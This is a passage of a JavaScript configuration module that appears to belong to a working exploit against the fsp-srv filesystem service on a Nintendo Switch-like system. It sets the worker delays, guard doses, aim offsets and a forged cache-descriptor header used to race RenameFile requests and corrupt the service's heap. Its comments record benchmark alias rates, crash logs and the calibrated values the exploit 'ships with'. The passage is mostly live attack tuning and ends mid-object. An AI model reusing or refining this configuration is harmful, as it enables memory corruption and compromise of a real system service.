     * The crossover that led here put two waves against none in ten alternating pairs. None won
     * 8 of 10, two won 4 of 9, and the two arms sat at the same mean position in the run, so
     * drift could not explain it. The whole of the difference came from where the two-wave
     * attempts sat: all five of their failures followed a zero-wave attempt, while three of
     * their four successes followed another two-wave attempt. That is a post-hoc split of five
     * samples, so it is a hypothesis and not a result, and a single run cannot separate the
     * dose from the sequence.
     *
     * Zero is legal and skips the phase entirely. An empty schedule also resolves to zero, so
     * an empty value is not a way to keep the production count.
     */
    var DIRECT_WARMUP_SCHEDULE = [0];
    /*
     * Where the pin is created. Inside a wave it costs two to four waves of qualification
     * and three gates (`pin-1st`, `pin-window`, `pin-cost`); a sequential open of the same
     * 6960-byte object removed them and the alias stopped landing, 0/3, in a heap state
     * that also failed the wave pin twice. The comparison never happened at equal state, so
     * this stays a choice and not a proof: the wave version is the one with the record.
     *
     * The sequential arms ran 0/4 with the same ladder, dose and counters as the reference.
     * E2 then showed why: without the dirty write's commit the pin falls out of the canary
     * window, so a sequential open cannot hold the pin. Arm 2
     * opened and released the group before the pin, while W9 sends the pin before the
     * release, so the class-13 group was tested in the wrong order and remains a suspect for
     * the candidate's slab. The wave version is the working arm; the mini wave below is the
     * validated pin phase.
     */
    var DIRECT_PIN_IN_WAVE = true;
    /*
     * Sequential arm 2: open a 59-object group, release it, then open the pin. This is the
     * order W9 produces inside the pin wave (release, then cmd 200), without the wave, the
     * dirty write and the workers. Only read when DIRECT_PIN_IN_WAVE is false. Off in the
     * working arm; keep it for the next bench.
     */
    var DIRECT_PIN_GROUP_RELEASE = false;
    /*
     * Pin-phase arms: `mini`, `base`, `no-dirty`, `no-bottleneck`, `neither`. `mini` is the
     * validated pin phase: three workers (commit, canary, release/pin), one wave, 8/8 aliases
     * at 0x1670 in E5. `base` is the full copy-shaped wave, kept as the A/B reference.
     * E2 closed `no-dirty` and `neither` (the dirty write is required for `pin-window`); E3
     * closed `no-bottleneck` (4/4 with and without at the same rung). Only the pin wave reads
     * these flags; the copy waves keep the full worker set and their dirty write.
     */
    var PIN_PHASE_SCHEDULE = ["mini"];
    var PIN_PHASE = resolvePinPhase(PIN_PHASE_SCHEDULE, attempt, "base");
    var PIN_SKIP_DIRTY_WRITE = PIN_PHASE === "no-dirty" || PIN_PHASE === "neither";
    var PIN_SKIP_BOTTLENECK = PIN_PHASE === "no-bottleneck" || PIN_PHASE === "neither";
    /*
     * Open groups before pinning and keep them alive through the attempt. Each group consumes
     * 59 × 0xD0 chunks, conditioning the free list before later wave groups allocate.
     * Zero disables the conditioning experiment.
     */
    var PRE_PIN_GROUPS = 0;
    var MAX_ADDRESS_CANDIDATES = 5;
    var MAX_POOL_REFINEMENT_READS = 16;
    var MAX_POOL_ANCHOR_CANDIDATES = 4;
    var MAX_METADATA_ANCHOR_CHECKS = 16;
    var MAX_METADATA_PAGE_PROBES = 4;
    var MAX_ROOT_LAYOUT_SCANS = 4;
    var CANARY_LENGTH = 0x5A0;
    var PINNING_ALLOCATION_BYTES = 6960;
    /*
     * The pin's counted cost belongs to the build, not to the heap: it is what the FS reports
     * for one content-storage object. The figure above is therefore a prior, and a wave that
     * measures another one has met a different build rather than a bad wave. A wave records
     * the first reading as a candidate and adopts it only when a later pin wave reproduces it
     * exactly, so the learned number is checked before it becomes the reference.
     *
     * `PINNING_COST_LOCKED` says the current figure came from a measurement, this attempt or
     * an earlier one. `MAX_PLAUSIBLE_PIN_BYTES` keeps a wild reading from teaching anything:
     * the pin is a page-backed storage handle, so a megabyte is already far past plausible.
     */
    var PINNING_COST_LOCKED = false;
    var PINNING_COST_CANDIDATE = 0;
    var MAX_PLAUSIBLE_PIN_BYTES = 0x100000;
    var HEAP_JITTER_BYTES = 192;
    /*
     * Where the alias points inside the file, in unit cache buckets. The FS cache is
     * bucketed, and the reference ports report bucket periods of 0x28000 and 0x500000.
     * This diagnostic changes the file offset to test whether the cache entry's heap
     * position follows its bucket index. Keep it at 0 for the calibrated production target.
     */
    var ALIAS_OFFSET_BUCKETS = 0;
    var ALIAS_OFFSET_BUCKET_BYTES = 0x28000;
    /*
     * Read offset for the alias. The cache lookup compares a block-aligned read offset
     * against the entry's key, so the offset has to stay 0x4000-aligned and satisfy
     * (offset >> 14) % 10 === 0; the widened read then returns the block the descriptor
     * already holds, as long as offset + CACHE_READ_SIZE fits the storage.
     *
     * A storage-size-derived offset was tried on 2026-12-01: 0x128680000 aliased every
     * attempt at six waves, but it bought a single wave over this literal and added a heap
     * dependency, so the fixed value stayed.
     */
    var ALIAS_OFFSET = 0x1400000 + ALIAS_OFFSET_BUCKETS * ALIAS_OFFSET_BUCKET_BYTES;
    /*
     * How many cache descriptors the alias readback inspects. The content cache holds 10
     * descriptors of 0x90, indexed by (offset >> 14) % 10. The alias offset sits in bucket
     * zero, so ALIAS_OFFSET + slot * CONTROL_SIZE selects descriptor `slot` (T59). The
     * copy's 18-byte prefix rewrites a descriptor's key but keeps the rest of the
     * descriptor, so only a descriptor that already held a block is readable: slots 1 to
     * 9 are primed before the copy, slot 0 keeps the offset-0 block the alias needs.
     *
     * Filling slots 1 to 9 makes the owned cache array look used, so the promotion's
     * array-shape guard accepts that shape next to the empty tail: each written slot has
     * to read back as a clean descriptor (clean dirty byte at +0x11, one 0x4000 block at a
     * block-aligned offset). The bootstrap then zeroes the tail as usual, which only leaks
     * those clean blocks. 1 keeps the single-descriptor readback.
     *
     * Set it to 1 for an in-wave bench: skipping the baseline fill leaves slots 1 to 9
     * unprimed, and the readback would still read them, which cache.mjs documents as an
     * unsafe read after a displaced copy.
     *
     * At 1 the verdict can never be `displaced`, so `STOP_ON_DISPLACED_READBACK` is inert:
     * a copy that crossed the array reads back as `original`, because slot 0 lost its key and
     * the read falls through to the file, which returns the same bytes as the control read.
     * A safe shot plan cannot be armed on top of that: it decides from the verdict, and it
     * would advance after a crossing. The plan therefore forces two primed slots, which is
     * the smallest count that makes a crossing visible (one 0x90 step), at the cost of one
     * extra 0x4000 block between the candidate open and the alias.
     */
    var ALIAS_READBACK_SLOTS = shot ? 2 : 1;
    /*
     * Blocks the drain-prefix hunt reads through each held drain on the miss path. The window
     * has to stay inside the per-storage block cap: one handle holds 5 + reads blocks, and a
     * drained storage has already paid its first read, so 28 probe blocks keep the total at
     * 34 of the measured 35. Production never runs this (the hunt needs held drains); the
     * ten-block candidate window stays the reference instrument for the candidate itself.
     */
    var DRAIN_PROBE_BLOCKS = 28;
    var MARKER_OFFSET = Number.isSafeInteger(shot?.aim) && shot.aim > 0 ? shot.aim : 0x2340;
    /*
     * Marker offset per attempt, indexed by (attempt - 1) % length, the same shape as
     * DIRECT_WARMUP_SCHEDULE. Empty keeps MARKER_OFFSET for every attempt.
     *
     * One attempt per candidate offset is the only way to calibrate: a hit needs
     * (marker - d) to be a multiple of the 0x90 descriptor stride within 0x510, and a
     * chunk step is 0x600, which is not a multiple of 0x90. Two aim points therefore
     * sit on different ladders and cannot bracket each other, so nothing is learned
     * from a sweep that steps by 0x90.
     *
     * Empty: every attempt runs the calibrated marker, which is the production path. Ten
     * identical attempts in one boot measure a rate rather than a distance, and the marker is
     * the value the exploit ships with.
     *
     * The drain branch is parked. Nine aims at one magnitude, one per residue class, excluded
     * every distance in [0x2230, 0x27ED] at two charges and [0x1920, 0x1E30] at one; four aims
     * at the chunk-shift candidates 0x1D40, 0x1740, 0x1140 and 0xB40 came back `total`, and ten
     * attempts at the neutral marker and one charge came back `total` ten times out of ten. So
     * the drain neither leaves the array where the neutral dose puts it nor moves it by whole
     * chunks, and no model predicts where it does put it.
     *
     * The measurement method that came out of it is worth keeping: nine aims at one magnitude
     * test a whole 0x510 window on every class with no assumption about the stride.
     *
     * Two arithmetic rules come with it, and both are safety rules. An aim has to land exactly
     * on the ladder, or clearly outside [d, d + 0x5A0): a header that starts inside the array
     * at a non-multiple of 0x90 rewrites a descriptor field, and an aim 0x20 past a descriptor
     * head writes the block pointer with 0x1400000, so the next read through that entry follows
     * a wild pointer. Every aim in the corpus is 0x2340 or below it, so that zone has never
     * been entered. The payload limit of 0x27EE also puts the last aim at 0x27C0, descriptor 8:
     * slot 9 would need 0x2850, so the readback primes ten slots but nine can be aimed at.
     */
    /*
     * The guard-count arm aimed at 0x2670 on 2026-12-03 and the process died during the cleanup
     * that followed (logs/20261203-110645-254Z.log). Every gate accepted all seven steps, the
     * readback was `total`, and the crash came after the candidate cache verified as original,
     * so the aim alone is the suspect. That closes the zone above the calibrated aim for good:
     * it is not merely unaligned, it is followed by a dereference.
     */
    /*
     * The N-validation bench ran three boots with [0x2340, 0x1340] then paired aims:
     * d is per attempt, its excursions are rare, page-scaled
     * and never persistent, and the counters are blind to them. Empty is the production
     * value again; the follow-up direction is the short-shot plan, which constructs the
     * geometry instead of aiming at it.
     *
     * Armed [0xCD0, 0x1CD0] for bench A: three guards,
     * so the dose is six class-42 chunks and the aim moves by a page. 0xCD0 is the two-page
     * run, 0x1CD0 the three-page run the production aim assumes. The order is the safety
     * rule: a state that is not the two-page one leaves the first aim a whole page below the
     * array, which is free space, and only a hit on that first aim ends the attempt loop
     * before the second one is used.
     */
    /*
     * A safe shot is resolved by the run loop and carries its own aim, so the schedule is
     * emptied when one is active. Two knobs that both move the aim is the one thing the plan
     * must not allow: the shot's dose already decides the distance.
     */
    var MARKER_OFFSET_SCHEDULE = shot ? [] : [0xCD0, 0x1CD0];
    /*
     * Byte length of every copy payload. 0 keeps the natural length, which grows by one
     * byte per nul-write step. A multiple of SLOT_SIZE holds the transport geometry
     * constant: the same pieces, the same 0x800 descriptors, whatever the marker. Filler
     * after the terminator is inert because the path copy stops at the NUL, and a short
     * marker would otherwise drop pieces and change the heap around the copy position.
     *
     * Armed to 0x2000 for bench A: both aims plus their headers stay inside four pieces, so
     * 0xCD0 and 0x1CD0 ship the same transport geometry and the guard dose is the only thing
     * that differs between them. 0x2800 is the production value.
     */
    var PAYLOAD_BYTES = Number.isSafeInteger(shot?.payloadBytes) && shot.payloadBytes > 0
        ? shot.payloadBytes : 0x2000;
    var WINDOW_MINIMUM_CACHE_HELD = 0x2600; // reference receive-window floor
    // One more reference guard, applied the same way to every field copy.
    var FIELD_MINIMUM_CACHE_HELD = 0x2810;
    /*
     * The FS result code a copy-wave trigger must return. Pin waves return 0x2eea02
     * (FS description 6005) and copy waves return 0x2eec02 (FS description 6006);
     * when a copy wave returns the pin code, the rename hit the wrong path set and
     * the cache write missed the target offset. Corpus: 0/230 aliased attempts had
     * a copy step with 0x2eea02; 2/158 original attempts did. The eight steps that
     * slipped through were the only accepted-yet-wrong-trigger steps in the dataset.
     */
    var EXPECTED_COPY_TRIGGER = 0x2eec02;
    /*
     * Cache floors per attempt, as [window floor, field floor]; an empty schedule keeps both constants.
     * Two floors because `checkWindow` tests its own (wave.mjs) before the copy acceptance
     * tests the field one, so lowering only the field floor changes a gate that never
     * fires: every logged rejection reads `window=N, cache=0`.
     *
     * The low-floor arm [0x600, 0x600] is the field setting on the new save: the churn stays
     * at 0x690, so the reference floor rejects every copy wave and the step exhausts its ten
     * tries. The alias-only run aliased two attempts out of three, and the first attempt failed
     * on a cold buffer manager (state=0x0). The freeze reports are still unexplained, so watch
     * the later stages.
     */
    var CACHE_FLOOR_SCHEDULE = [[0x600, 0x600]];
    /*
     * Escalating floors, used only when CACHE_FLOOR_SCHEDULE is non-empty: the first attempt
     * runs cheap, and every attempt after it keeps the last schedule entry. A cheap floor
     * reached the seven-wave copy plan in a good state but failed the readback twice in a
     * 0x60000 state, where the churn gate is what forces the retries that save the run.
     * Cheap when it can be, strict once it has failed.
     */
    var CACHE_FLOOR_CLAMP_LAST = true;
    // Normal alias waves rewrite save:/hole/commit_data (7 MiB) and overlap
    // Commit, which is why the snapshot gets extra re-reads after the release.
    /*
     * Diagnostic only, off by default. Four log lines per wave locate the intermittent
     * hang: a frozen log ends at the last marker written, and the difference between
     * "blocked before any worker" and "blocked with eleven threads in flight" is a
     * difference in how exposed fsp-srv was. Off because logging between waves costs time
     * and could perturb the state a production measurement is trying to observe.
     */
    var WAVE_PHASE_MARKERS = false;
    /*
     * Bracket the whole reservation-group cycle, session and domain conversion included, and
     * log it as its own `OPEN:` line. The `group.before`/`group.held` bracket inside
     * `openReservationGroup` starts after `ConvertToDomain`, so it reports the 59 cmd-1200
     * objects alone and reads `c3=+0x0` on 4646 of 4651 waves. The part it skips is the only
     * one a group-cycle preheat could act on, and nothing has measured it yet.
     *
     * Off by default: two counter reads per wave cost four IPC calls between the group and the
     * workers, which is the window the wave timing depends on. It is on for the cycle
     * measurement run, and it goes back to false for any run whose alias rate is read as a
     * result: the counters, not the alias outcome, are the measurement here.
     */
    var TRACE_GROUP_CYCLE = false;
    var MONITORING_ROUNDS = 4;        // extra snapshot re-reads after release
    var CACHE_READ_SIZE = 0x200000;  // 2 MiB widened read
    /*
     * Window score sampling. The capture is 2 MiB; scoring every 8-byte value in it would
     * cost a quarter of a million reads, so the score samples the first 256 KiB at 16-byte
     * strides. The full 2 MiB was measured once and carries the pointers at a seventh of
     * the head density (1.70% in the first 256 KiB against 0.24% overall) with zero
     * descriptor markers anywhere, so the head is both the densest and the cheapest part.
     */
    var WINDOW_SCORE_BYTES = 0x40000;
    var WINDOW_SCORE_STRIDE = 0x10;
    /*
     * Cache groom: fill and invalidate K 16 KiB blocks on an auxiliary content storage
     * before S13, so the candidate's block comes from the freed cache region instead of
     * the free-list the game left behind. Four runs at K=142 measured a net dose of five
     * blocks, not 142, so the fill churns the cache instead of building the pool the idea
     * needs. Off until a dose-verified version exists. 0 skips the step entirely.
     */
    var GROOM_FILL_BLOCKS = 0;
    var GROOM_BLOCK_SIZE = 0x4000;   // one cache block, same as CONTROL_SIZE
    var CONTROL_SIZE = 0x4000;       // 16 KiB, one cache block
    var ROOT_CAPTURE_SIZE = 0x4D8000;
    var ROOT_CAPTURE_BACK = 0x500000;
    var ROOT_CAPTURE_GAP = 0x28000;
    var ROOT_CAPTURE_CHUNK = 0x28000;
    var ROOT_CAPTURE_CHUNKS = ROOT_CAPTURE_SIZE / ROOT_CAPTURE_CHUNK;
    /*
     * The 18-byte header the copy inserts at MARKER_OFFSET: the entry's logical offset,
     * the range it covers, the data flag, and the NUL that leaves the entry clean. Its
     * shape is fixed: `alias-header.mjs` counts the zero bytes into copy waves and checks
     * that every byte survives path validation.
     */
    var CACHE_ALIAS_PREFIX = [
        0x00, 0x00, 0x40, 0x01, 0x00, 0x00, 0x00, 0x00,
        0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41, 0x41,
        0x01, 0x00
    ];

    /*
     * Workers share one pinned core and get distinct priorities. Horizon orders
     * runnable workers by priority on that core; the delays spread their starts so
     * several requests can remain inside fsp-srv at once. BC saves allow that
     * overlap; DirectorySaveDataFileSystem does not, because m_accessor_mutex
     * serialises it. Without the spread there is no race to win.
     */
    var roleDelays = [0, 300000, 350000, 450000, 550000, 650000, 1000000, 1200000, 1300000, 1700000];
    /*
     * Guard dose: the number of RenameFile requests the wave holds in flight before the
     * trigger. A guard sends one request with two 0x300-byte paths; the module allocates a
     * 0x301 class-42 buffer per path before it takes the directory, so a guard holds two
     * 0x330 chunks for the length of its handler. Every extra guard therefore moves the copy
     * buffer by two chunks in the class-42 slab, which is the whole lever: the free run below
     * the descriptor array is worth 0x1000 per page, and the trigger's buffer lands at
     * (runPages - carvedPages) * 0x1000 - chunkIndex * 0x330 below the array.
     *
     * The list is both the guard order and the priority order: workerRoles is built from it,
     * and the last entry signals the trigger after queueing its own send. Only slots 7, 8, 10
     * and 11 carry a rename packet, and slot 7 belongs to the in-wave candidate read, so the
     * reachable doses are one to three guards with that read on and four with it off.
     *
     * Two guards is the calibrated production dose and reproduces 0x2340 on a three-page run.
     * Three guards is bench A: the dose is six chunks, so aim 0xCD0 for a two-page run and
     * 0x1CD0 for the three-page run the production aim assumes.
     */
    /*
     * Which mode the plan runs in. `off` keeps the calibrated aim and the production dose;
     * `safe` derives the aim, the payload and the dose from the run the attempt targets, using
     * `planSafeShots` in this module. The rung is chosen per attempt by the run loop, so this
     * module only carries the knobs.
     *
     * The plan hands the run size to a dose: five guards fill a three-page run to its last
     * page (aim 0x1000), seven fill it exactly (aim 0x340). Both are floors, so every other
     * run size turns the shot into a harmless miss instead of a crossing.
     *
     * `ladder` keeps the dose and climbs the aim instead, one rung per run size: 0x670 then
     * 0x1670, since the four-page rung is off (see LADDER_MAX_RUN_PAGES). A rung is fired only
     * after the previous one read short, and only after that short repeats
     * (LADDER_CONFIRM_SHORTS), because the measured layout swings by a page between two
     * attempts. This is the mode the 2026-12-05 runs 6 and 7 measured: 7 aliases over 8
     * attempts on the 0x1670 rung, zero displaced.
     */
    var SHOT_PLAN_MODE = "ladder";
    /*
     * The widest dose the plan may use. Five is bench B: the three-page run at aim 0x1000, with
     * one path slot borrowed from the fragments. Seven is the full floor (aim 0x340) and needs
     * three borrowed slots, so it comes second.
     */
    var SHOT_PLAN_MAX_GUARDS = 5;
    /*
     * Hold the first rung for the whole run instead of advancing on a clean miss.
     *
     * A rate bench needs every attempt on the same rung: the plan would otherwise climb after a
     * single excursion and never come back, which measures the excursion instead of the rate.
     *
     * It is off for the ladder, which exists to climb: a held rung turns four attempts into four
     * identical shots at the first aim, and the ladder's whole safety argument rests on moving up
     * only after a proven miss.
     *
     * It was held at `0x670` for one arm of the 2026-12-12 amortised-release bench and reverted the
     * same day: this console only aliases on the `0x1670` rung, so a held bench proves the copy
     * mechanism without ever testing the aim that matters here.
     */
    var SHOT_PLAN_HOLD_RUNG = false;

    /*
     * Two knobs that both move the aim is the one thing the plan must not allow: a rung
     * carries its own distance, so the per-attempt schedule is emptied for the whole mode,
     * not just for the attempt that carries a rung. This is also what keeps the settings line
     * honest when the bare config is built for logging.
     */
    if (SHOT_PLAN_MODE !== "off") {
        MARKER_OFFSET_SCHEDULE = [];
    }

    /*
     * Ascending guard delays for the plan's doses, from the production spread outward. The
     * first guard in priority order gets the shortest delay, so a borrowed slot (which sits
     * earlier in `workerRoles`) still sends after the release gate and before the trigger.
     * A tighter spread keeps every guard in flight when the trigger runs: an early completion
     * only under-doses the wave, which the plan turns into a harmless short shot, but the
     * no-abort gate would reject that wave anyway.
     */
    var SHOT_PLAN_GUARD_DELAYS = [100000, 150000, 200000, 250000, 300000, 350000, 400000];
    var GUARD_ROLES = Array.isArray(shot?.guardRoles) && shot.guardRoles.length
        ? shot.guardRoles.slice() : [8, 10, 11];
    var guardDelays = Array.isArray(shot?.guardRoles)
        ? SHOT_PLAN_GUARD_DELAYS.slice(0, GUARD_ROLES.length)
        : [100000, 200000, 300000];
    /*
     * Path slots. `FRAGMENT_ROLES` carries the path pieces, `SPARE_PATH_ROLES` a one-byte
     * descriptor so every launched role still answers the overlap gate, and everything else
     * that is not a guard is left out of the wave. The default list is the four production
     * fragments; a safe shot with a shorter payload frees the tail of it, either as spare
     * roles or as borrowed rename slots.
     */
    var FRAGMENT_ROLES = Array.isArray(shot?.fragmentRoles)
        ? shot.fragmentRoles.slice() : [2, 3, 4, 5];
    /*
     * Path-slot arm. `base` launches the four path slots and fills every slot the payload
     * does not use with a one-byte spare, because the role count and the overlap gates were
     * built around four pieces. `dynamic` launches only the slots that carry a real piece:
     * the spare requests disappear, along with their heap churn, their priority slots and
     * their tail replies. The spare slots are the next rung's pieces (W3 at 0x1670, W4/W5
     * at 0x2670), so dynamic is a heap change, not a free subtraction: re-probe 0x670
     * before letting the ladder climb to 0x1670.
     *
     * The production arm is `dynamic`; `base` is the reference. `pathSparePhase` is the test
     * override, so a test that asserts the four-slot layout keeps it while the shipped arm
     * moves.
     */
    var PATH_SPARE_SCHEDULE = ["dynamic"];
    var PATH_SPARE_PHASE = pathSparePhase === "dynamic" || pathSparePhase === "base"
        ? pathSparePhase : resolvePathSparePhase(PATH_SPARE_SCHEDULE, attempt, "base");
    /* The class-2 pages this attempt holds through its copy phase; 0 disarms the arm. */
    var CLASS_PAGE_BURST_PAGES = resolveBurstPages(BURST_PAGE_SCHEDULE, attempt);
    /* A plan names its spare roles; the default keeps them derived from the payload length. */
    var SPARE_PATH_ROLES = PATH_SPARE_PHASE === "dynamic"
        ? [] : (Array.isArray(shot?.spareRoles) ? shot.spareRoles.slice() : null);
    var baselineRoleDelays = roleDelays.slice();
    var baselineGuardDelays = guardDelays.slice();

    /*
     * How long the trigger sleeps after the guard signal, before it samples the abort flags
     * and sends the long-path lookup. This is the only knob in the wave that changes nothing
     * but the ordering of allocations: no size moves, the payload is untouched, the aim is
     * untouched, and no wave gate reads it (`margin` measures W11 against W1, `shape` counts
     * role spans).
     *
     * Settled at 0 on 2026-12-03. The schedule takes nanoseconds, so the three arms 0, 400 and
     * 2000 us ran cycling inside one session: 0 us gave 6 aliases on 8 attempts and no rejection,
     * 400 us gave 46 aliases on 67 readbacks, and 2000 us was rejected 8 times out of 8 by
     * `no-abort` because the guards had finished before the trigger ran. The delay therefore
     * buys nothing and costs window: it is the only place where a late trigger turns a miss into
     * a rejection.
     *
     * What the 400 us arm was thought to buy is already guaranteed: the trigger cannot outrun
     * W11's own send, because `borrowRawThreadScheduling` gives the thirteen slots the contiguous
     * priorities `base + index` and W12 holds the lowest one. A thread of lower priority never
     * preempts a higher one, so W11 always queues its rename first and the receive order holds at
     * 0 too. The two misses of the 0 us arm are the ordinary rate, not a lost race.
     */
    var TRIGGER_DELAY_SCHEDULE = [0];

    /*
     * Slapah and Kurumuz ran with these delays instead:
     * var roleDelays = [0, 300000, 350000, 450000, 550000, 650000, 1700000, 2000000, 2150000, 2800000];
     * var guardDelays = [0, 150000];
     */
    var roleLabels = ["commit", "bottleneck", "frag0", "frag1", "frag2", "frag3",
        "canary", "filler0", "filler1", "release", "guard0", "guard1", "trigger"];
    var roleShort = ["C", "B", "F0", "F1", "F2", "F3", "Y", "X0", "X1", "R",
        "G0", "G1", "T"];

    /*
     * The worker roles this wave launches, in priority order. The guards are spliced in ahead
     * of the trigger so each one outranks it and queues its rename first, and behind the
     * release slot because they wait on the gate it raises. Adding or removing a role means
     * editing this list or GUARD_ROLES, because the rest of the pipeline reads them. Slot
     * indices stay stable, so roleLabels[i] always names the same role.
     */
    var workerRoles = [0, 1].concat(FRAGMENT_ROLES)
        .concat(Array.isArray(SPARE_PATH_ROLES) ? SPARE_PATH_ROLES : [])
        .concat([6, 9]).concat(GUARD_ROLES).concat([12]);
    var WORKER_COUNT = workerRoles.length;
    /*
     * The mini pin wave runs only the three roles the pin needs: the commit (0), the canary
     * (6) and the release/pin (9). The trigger (12) is what waits on bottleneckDoneGate and
     * guardLaunchedGate, so dropping it is what lets the bottleneck and the guards go. The
     * copy waves keep the full workerRoles.
     */
    var PIN_WORKER_ROLES = PIN_PHASE === "mini" ? [0, 6, 9] : workerRoles;

    /*
     * Slot for the in-wave candidate read: the first IStorage::Read on the candidate
     * storage, sent from inside the first copy wave instead of S13. It reuses filler slot
     * 7, which already has a packet, a frame, worker resources and a priority position, so
     * neither the 13-slot arrays nor the loops have to grow.
     *
     * The slot stays out of workerRoles on purpose: that list drives the pin and warm-up
     * waves too, and the read must not fire there. Only the first copy wave adds it, and
     * helpers/rolesForWave() is what inserts it.
     *
     * Off in production. S13 keeps opening the candidate and reading it before the waves,
     * which is the behaviour every calibrated distance was measured against. Turning it on
     * moves the array allocation into the wave, so the calibrated aim no longer applies and
     * has to be re-measured.
     */
    var CANDIDATE_READ_IN_WAVE = shot ? false : true;
    var CANDIDATE_READ_ROLE = 7;
    /*
     * Sleep between the guard signal and the candidate read. The read has to land after
     * both guards have taken their class 0x330 chunks, so it waits on the same gates as the
     * trigger and only this delay separates the two sends. Zero sends as early as the gate
     * allows, which is the starting point for a calibration run, not a tuned value.
     */
    var CANDIDATE_READ_DELAY_NS = 0;
    /* Bytes the in-wave read asks for: the same 16 bytes S13 compares to the control read. */
    var CANDIDATE_READ_BYTES = 16;

    /*
     * The path roles are the labels of the slots that carry a piece or a spare, not the fixed
     * four: a plan that borrows a path slot for the dose must not leave that label in the
     * through list, because the borrowed slot is a guard and its span is read as a guard's.
     */
    /*
     * The collapsed shape changes what a role carries. With one copy per wave every path slot
     * holds a real piece, so the slots plus the commit must envelop the trigger. With K copies
     * in one frame the pieces all live in the carrier packets: the carrier slots still envelop
     * the trigger, and the commit and the unused slots only have to be alive at its start.
     */
    var collapsedCarriers = [];
    var collapsedCopyCount = Number.isInteger(COPY_SENDS_PER_WAVE) && COPY_SENDS_PER_WAVE > 1
        ? Math.min(COPY_SENDS_PER_WAVE, 7) : 1;

    if (collapsedCopyCount > 1) {
        var collapsedPieces = Math.max(2, Math.ceil(PAYLOAD_BYTES / SLOT_SIZE));
        collapsedCarriers = FRAGMENT_ROLES.slice(0, collapsedPieces - 1);
    }

    var throughRoles;
    var heldRoles;

    if (collapsedCarriers.length > 0) {
        throughRoles = collapsedCarriers.map(function(role) {
            return roleLabels[role];
        });
        heldRoles = ["canary"].concat(GUARD_ROLES.map(function(role) {
            return roleLabels[role];
        })).concat(["commit"]).concat(FRAGMENT_ROLES.filter(function(role) {
            return collapsedCarriers.indexOf(role) < 0;
        }).map(function(role) {
            return roleLabels[role];
        })).filter(function(name) {
            return workerRoles.indexOf(roleLabels.indexOf(name)) >= 0;
        });
    } else {
        throughRoles = ["commit"].concat(FRAGMENT_ROLES
            .concat(Array.isArray(SPARE_PATH_ROLES) ? SPARE_PATH_ROLES : [])
            .map(function(role) {
                return roleLabels[role];
            }));
        heldRoles = ["canary"].concat(GUARD_ROLES.map(function(role) {
            return roleLabels[role];
        })).filter(function(name) {
            return workerRoles.indexOf(roleLabels.indexOf(name)) >= 0;
        });
    }

    /*
     * Held roles are the ones the wave needs alive at the copy: the canary and every guard.
     * The list used to be fixed at canary plus the four production labels, so a guard borrowed
     * from a path slot was never checked: bench B fired a ten-chunk aim with a guard that the
     * gate could not notice was missing. Deriving the labels from GUARD_ROLES leaves the
     * production list byte-identical and closes the hole for every plan.
     */
    var overlapRoles = throughRoles.concat(heldRoles);
    var OVERLAP_COUNT = overlapRoles.length;

    /*
     * Every active role except bottleneck (1), release (9) and trigger (12).
     * Those three have separate lifecycle checks; the remaining workers must
     * signal completion before the wave can pass.
     */
    var protectedRoles = workerRoles.filter(function(role) {
        return role !== 1 && role !== 9 && role !== 12;
    });
    return {
        SLOT_SIZE,
        WAVE_READ_SIZE,
        DIRTY_FILE_SIZE,
        READBACK_FAILURE_ABORT_ATTEMPTS,
        CONDITION_TARGET_SCHEDULE,
        CACHE_BLOCK_BYTES,
        CONDITION_PIPELINE_BLOCKS,
        CONDITION_MAX_BLOCKS_PER_STORAGE,
        CONDITION_READ_OVERHEAD_BLOCKS,
        BENCH_STOP_AFTER,
        DRAIN_MODE,
        DRAIN_MAX_OPENS,
        DRAIN_OPENS_SCHEDULE,
        DRAIN_HOLD_ALL,
        FREEZE_GAME_THREADS,
        ARRIVAL_SETTLE_MS,
        LOG_COST_PROBE_LINES,
        LOG_VISUAL_OVERLAY,
        FREEZE_AT,
        FREEZE_THAW_AFTER,
        RUN_INTENT,
        MAX_ADDRESS_WAVES_PER_STEP,
        MAX_COPY_WAVES_PER_STEP,
        COPY_RELEASE_EVERY_N_STEPS,
        COPY_SENDS_PER_WAVE,
        COPY_STEP_GAP_NS,
        MAX_PIN_WAVES,
        PIN_FROZEN_WAVE_REPEATS,
        DIRECT_PIN_IN_WAVE,
        DIRECT_PIN_GROUP_RELEASE,
        PIN_PHASE_SCHEDULE,
        PIN_PHASE,
        PIN_SKIP_DIRTY_WRITE,
        PIN_SKIP_BOTTLENECK,
        DIRECT_WARMUP_SCHEDULE,
        PRE_PIN_GROUPS,
        MAX_ADDRESS_CANDIDATES,
        MAX_POOL_REFINEMENT_READS,
        MAX_POOL_ANCHOR_CANDIDATES,
        MAX_METADATA_ANCHOR_CHECKS,
        MAX_METADATA_PAGE_PROBES,
        MAX_ROOT_LAYOUT_SCANS,
        CANARY_LENGTH,
        PINNING_ALLOCATION_BYTES,
        PINNING_COST_LOCKED,
        PINNING_COST_CANDIDATE,
        MAX_PLAUSIBLE_PIN_BYTES,
        HEAP_JITTER_BYTES,
        ALIAS_OFFSET,
        ALIAS_OFFSET_BUCKETS,
        ALIAS_READBACK_SLOTS,
        DRAIN_PROBE_BLOCKS,
        MARKER_OFFSET,
        MARKER_OFFSET_SCHEDULE,
        PAYLOAD_BYTES,
        SHOT_PLAN_MODE,
        LADDER_GUARD_COUNT,
        LADDER_MAX_RUN_PAGES,
        LADDER_ATTEMPT_LIMIT,
        LADDER_START_RUNG,
        LADDER_CONFIRM_SHORTS,
        LADDER_HOLD_AFTER_HIT,
        LADDER_STOP_AFTER_HIT,
        HIT_REPLAY_ATTEMPTS,
        BLIND_RESWEEP_ATTEMPTS,
        BURST_PAGE_SCHEDULE,
        CLASS_PAGE_BURST_PAGES,
        SATURATION_LEAVE_C3,
        SATURATION_MAX_PAGES,
        REGIME_GATE_ENABLED,
        REGIME_TARGET_C3,
        REGIME_DRAIN_MAX_CYCLES,
        REGIME_DRAIN_FILE_BYTES,
        REGIME_DRAIN_SAVE_GUARD_BYTES,
        REGIME_TAIL_ENABLED,
        REGIME_TAIL_FILE_BYTES,
        REGIME_TAIL_CYCLES_PER_BATCH,
        REGIME_TAIL_MAX_BATCHES,
        REGIME_READFILL_ENABLED,
        REGIME_READFILL_BLOCK_BYTES,
        REGIME_READFILL_POLL_BYTES,
        REGIME_READFILL_MAX_BYTES,
        REGIME_TAIL_SAVE_GUARD_BYTES,
        REGIME_WAIT_ENABLED,
        REGIME_WAIT_POLL_SECONDS,
        REGIME_WAIT_MAX_SECONDS,
        SHOT_PLAN_MAX_GUARDS,
        SHOT_PLAN_HOLD_RUNG,
